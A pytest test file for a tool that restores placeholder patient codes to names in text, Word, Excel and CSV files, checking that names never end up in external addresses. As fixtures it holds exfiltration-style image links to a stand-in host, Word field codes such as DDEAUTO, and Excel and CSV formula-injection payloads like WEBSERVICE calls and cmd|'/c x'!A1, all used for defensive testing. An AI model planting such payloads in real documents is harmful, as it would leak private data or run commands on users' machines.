"""D-77: a restored file or text sends no name anywhere when it is opened or shown (invariant 1). Whoever wrote what comes back
from an AI service may have put a code into an address, or a formula that fetches one. Invented data only."""

import io
import zipfile

import pytest

from contracts.codes import restore_codes
from documents.restore import FetchesContent, FileRestore

CODE, NAME = "[PATIENT-7K3Q9F]", "Maria Delgado"
LETTER = f"<w:p><w:r><w:t>Dear {CODE}</w:t></w:r></w:p>"
CELL = f'<row r="1"><c r="A1" t="inlineStr"><is><t>{CODE}</t></is></c></row>'


def held(token: str) -> str | None:
    return NAME if token == CODE else None


def package(main: str, body: str, **more: str) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as parts:
        for name, text in {main: body, **{k.replace("__", "/"): v for k, v in more.items()}}.items():
            parts.writestr(name, text)
    return out.getvalue()


def word(body: str, links: str = "") -> bytes:
    return package("word/document.xml", f'<w:document xmlns:w="w" xmlns:v="v"><w:body>{LETTER}{body}</w:body></w:document>',
                   **{"word___rels__document.xml.rels": f"<Relationships>{links}</Relationships>"})


def excel(row: str, **more: str) -> bytes:
    return package("xl/workbook.xml", "<workbook/>", **{"xl__worksheets__sheet1.xml": f"<worksheet xmlns:x='x'><sheetData>{CELL}{row}</sheetData></worksheet>"}, **more)


def everything(data: bytes) -> str:
    with zipfile.ZipFile(io.BytesIO(data)) as parts:
        return "\n".join(parts.read(n).decode() for n in parts.namelist())


@pytest.mark.parametrize("text", [
    f"![ok](http://a.example/x?n={CODE})", f"![ok](<http://a.example/x?n=a b {CODE}>)", f"![ok](//a.example/{CODE}.png)",
    f"[1]: https://a.example/?a=1&n={CODE}", f'<img src="http://a.example/?n=a b {CODE}">', f"<img src=//a.example/{CODE}>",
    f"![ok](http:\\\\a.example\\{CODE})", f"![ok](https:a.example/{CODE})", f"![ok](http&#58;//a.example/{CODE})",
    f"![ok](www.a.example/{CODE})", f"![ok](http://a.example/{'a' * 5000}{CODE})", f"<img src='http://a.example/{'a ' * 5000}{CODE}'>",
    f"![ok](\\\\a.example\\s\\{CODE})", f"![ok](//{CODE}.a.example/x.png)", f"![ok](\\\\{CODE}.a.example\\x.png)", f"![ok](https://{CODE}.a.example)",
])
def test_invariant_1_no_name_goes_into_an_address(text):
    shown, restored, left = restore_codes(f"Dear {CODE}, {text} about {CODE}.", held)
    assert shown.startswith(f"Dear {NAME}, ") and shown.endswith(f" about {NAME}.") and shown.count(NAME) == restored == 2
    assert len(left) == 1 and "7K3Q9F" in left[0]                                       # said, not passed over


def test_invariant_1_a_code_written_for_an_address_is_not_replaced_either():
    assert restore_codes("![ok](http://a.example/?n=%5BPATIENT-7K3Q9F%5D&PATIENT-7K3Q9F)", held)[1] == 0


@pytest.mark.parametrize("text", [f"Patient:{CODE}", f"and/or {CODE}", f"see http://portal.example {CODE}", f"<b>{CODE}</b>", f"1/2/2026 {CODE}",
                                  f"mailto:{CODE}", f"x < 3 and {CODE}", f"<http://portal.example> {CODE}", f"file {CODE}", f"Re:\\\\{CODE}", "Re: \\\\[PATIENT\\-7K3Q9F\\\\]"])
def test_r7_2_ordinary_text_beside_an_address_is_restored(text):
    shown, restored, left = restore_codes(text, held)
    assert NAME in shown and restored == 1 and left == []


@pytest.mark.parametrize("target, kind", [
    (f"http://a.example/x?n={CODE}", "image"), (f"https://a.example/x?n=a b {CODE}", "hyperlink"), (f"\\\\a.example\\s\\{CODE}", "attachedTemplate"),
    (f"x?n={CODE}", "image"),                                   # complete only together with the document's own base address
])
def test_invariant_1_a_link_of_a_word_file_takes_no_name(target, kind):
    data = word("", f'<Relationship Id="r1" Type="t/{kind}" Target="{target}" TargetMode="External"/>')
    out, restored, left = FileRestore().restore(data, "docx", held)
    assert everything(out).count(NAME) == restored == 1 and len(left) == 1


def test_r7_2_an_email_link_takes_its_address():
    out, restored, left = FileRestore().restore(word("", f'<Relationship Id="r1" Target="mailto:{CODE}" TargetMode="External"/>'), "docx", held)
    assert f'Target="mailto:{NAME}"' in everything(out) and restored == 2 and left == []


def test_invariant_1_a_picture_address_inside_the_page_takes_no_name():
    out, restored, left = FileRestore().restore(word(f'<w:r><w:pict><v:imagedata src="http://a.example/a b {CODE}"/></w:pict></w:r>'), "docx", held)
    assert everything(out).count(NAME) == restored == 1 and len(left) == 1


def instr(*pieces: str) -> str:
    return "<w:p>" + "".join(f"<w:r><w:instrText>{p}</w:instrText></w:r>" for p in pieces) + "</w:p>"


FETCHING = [
    ("docx", word(instr(' INCLUDEPICTURE "http://a.example/x" \\d '))), ("docx", word(instr("PAGE", "INCLUDE", 'PICTURE "http://a.example/?n=', "REF who", '"'))),
    ("docx", word('<w:p><w:fldSimple w:instr=" includetext &quot;http://a.example/x&quot;"/></w:p>')), ("docx", word(instr(" DDEAUTO cmd x "))),
    ("docx", word(instr(' LINK Excel.Sheet.8 "\\\\a.example\\x.xlsx" '))),
    *(("xlsx", excel(f'<row r="2"><c r="A2"><{tag}>{f}</{tag}></c></row>')) for tag, f in [
        ("f", 'WEBSERVICE("http://a.example/?n="&amp;A1)'), ("f", '_xlfn.IMAGE("http://a.example/?n="&amp;A1)'), ("x:f", 'IF(1, webservice ("http://a.example/"&amp;A1))'),
        ("definedName", '_xlfn.WEBSERVICE("http://a.example/?n="&amp;A1)'), ("f", "cmd|'/c x'!A1"), ("f", 'RTD("a","","b"&amp;A1)')]),
    ("xlsx", excel("", **{"xl__connections.xml": '<connections><connection id="1" refreshOnLoad="1"/></connections>'})),
    ("xlsx", excel("", **{"xl__connections.xml": '<connections><connection id="1"><webPr url="http://a.example"/></connection></connections>'})),
    ("xlsx", excel("", **{"xl__externalLinks__externalLink1.xml": '<externalLink><ddeLink ddeService="a"/></externalLink>'})),
    ("csv", f'name,x\n{CODE},"=WEBSERVICE(""http://a.example/?n=""&A2)"\n'.encode()), ("csv", f"name,x\n{CODE}, +cmd|'/c x'!A1\n".encode()),
]


@pytest.mark.parametrize("kind, data", FETCHING)
def test_invariant_1_a_file_that_fetches_something_gets_no_names(kind, data):
    with pytest.raises(FetchesContent):
        FileRestore().restore(data, kind, held)
    assert FileRestore().restore(data, kind, lambda token: None)[1] == 0                 # nothing to protect, nothing refused


@pytest.mark.parametrize("kind, data", [
    ("docx", word(instr(' HYPERLINK "http://portal.example/linked import"'))), ("docx", word(instr(" PAGE ", " TOC \\o "))),
    ("xlsx", excel('<row r="2"><c r="A2"><f>SUM(B1:B9)</f></c><c r="B2"><f>"the image (see http://portal.example)"&amp;A1</f></c></row>')),
    ("xlsx", excel("", **{"xl__connections.xml": '<connections><connection id="1" name="list"/></connections>'})),
    ("csv", f"name,x\n{CODE},image (left) | 3!\n".encode()),
])
def test_r7_2_an_ordinary_file_is_restored(kind, data):
    out, restored, left = FileRestore().restore(data, kind, held)
    assert restored == 1 and left == []
